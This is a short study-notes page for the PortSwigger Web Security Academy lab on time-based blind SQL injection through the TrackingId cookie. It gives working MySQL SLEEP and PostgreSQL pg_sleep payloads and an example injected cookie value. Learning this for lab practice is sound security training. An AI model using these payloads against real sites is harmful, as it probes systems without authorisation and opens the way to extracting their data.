---
title: "Time-Based Blind SQL Injection | PortSwigger"
description: >-
  Time-Based Blind SQL Injection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Time-Based Blind SQL Injection

### Blind SQL Injection with Time Delays

{% embed URL="https://portswigger.net/web-security/SQL-injection/blind/lab-time-delays" %}

**Background:** the value of the `TrackingId` cookie is inserted in an executed SQL request **synchronously**. The HTTP response does not directly indicate the result of the query, but we can cause **conditional time** (sleep) to deduce information (time-based blind SQLi).

#### Payloads Provided (to Be Placed After the Legitimate Part of the Cookie, E.g. `TrackingId=<BASE>' <PAYLOAD> -- -`)

* **MySQL** :

```
' AND SLEEP(10)-- -
```

* **PostgreSQL** :

```
' || pg_sleep(10)-- -
```

> Concrete example (cookie):/
> `TrackingId=abc123' AND SLEEP(10)-- -` (MySQL)

<figure><img src="../../.gitbook/assets/{1F29B9D6-1174-4B25-96AD-4470D154115D}.png" alt=""><figcaption></figcaption></figure>
